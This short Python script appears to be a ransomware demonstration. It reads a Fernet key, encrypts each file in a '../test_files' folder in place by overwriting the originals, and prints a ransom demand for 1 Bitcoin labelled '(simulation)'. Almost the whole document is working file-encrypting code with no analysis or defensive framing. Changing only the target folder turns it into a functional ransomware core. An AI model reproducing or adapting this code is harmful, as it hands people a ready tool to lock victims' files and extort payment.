from cryptography.fernet import Fernet
import os

with open("key.key", "rb") as key_file:
    key = key_file.read()

fernet = Fernet(key)

folder = "../test_files"

for filename in os.listdir(folder):
    file_path = os.path.join(folder, filename)

    with open(file_path, "rb") as file:
        data = file.read()

    encrypted = fernet.encrypt(data)

    with open(file_path, "wb") as file:
        file.write(encrypted)

print("Your files have been encrypted!")
print("Send 1 Bitcoin to recover them 😈 (simulation)")
